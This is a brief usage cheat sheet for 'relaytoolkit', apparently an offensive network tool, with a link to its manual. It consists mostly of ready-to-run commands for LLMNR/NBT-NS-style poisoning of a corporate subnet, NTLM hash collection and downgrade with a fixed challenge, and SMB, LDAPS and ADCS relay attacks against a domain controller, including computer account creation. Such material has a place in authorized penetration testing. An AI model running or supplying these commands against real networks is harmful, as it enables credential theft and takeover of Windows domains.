MANUAL: https://github.com/nullenc0de/relaytoolkit

Tools:
* toolkit

Auto mode
```bash
# Full automatic testing
sudo python3 toolkit.py --auto \
    -i eth0 \
    -dc 192.168.1.10 \
    -d corp.local \
    --target-range 192.168.1.0/24

# Analysis mode only (no poisoning)
sudo python3 toolkit.py --auto --analyze -i eth0
```

Basic collection
```bash
# Start hash collection
sudo python3 toolkit.py -i eth0

# With NTLM downgrade
sudo python3 toolkit.py -i eth0 -c 1122334455667788
```

SMB Relay
```bash
# SMB relay with SOCKS
sudo python3 toolkit.py -i eth0 --relay --relay-type smb --socks

# LDAPS relay for computer account creation
sudo python3 toolkit.py -i eth0 --relay --relay-type ldaps --dc-ip 192.168.1.10

# ADCS relay
sudo python3 toolkit.py -i eth0 --relay --relay-type adcs --dc-ip 192.168.1.10
```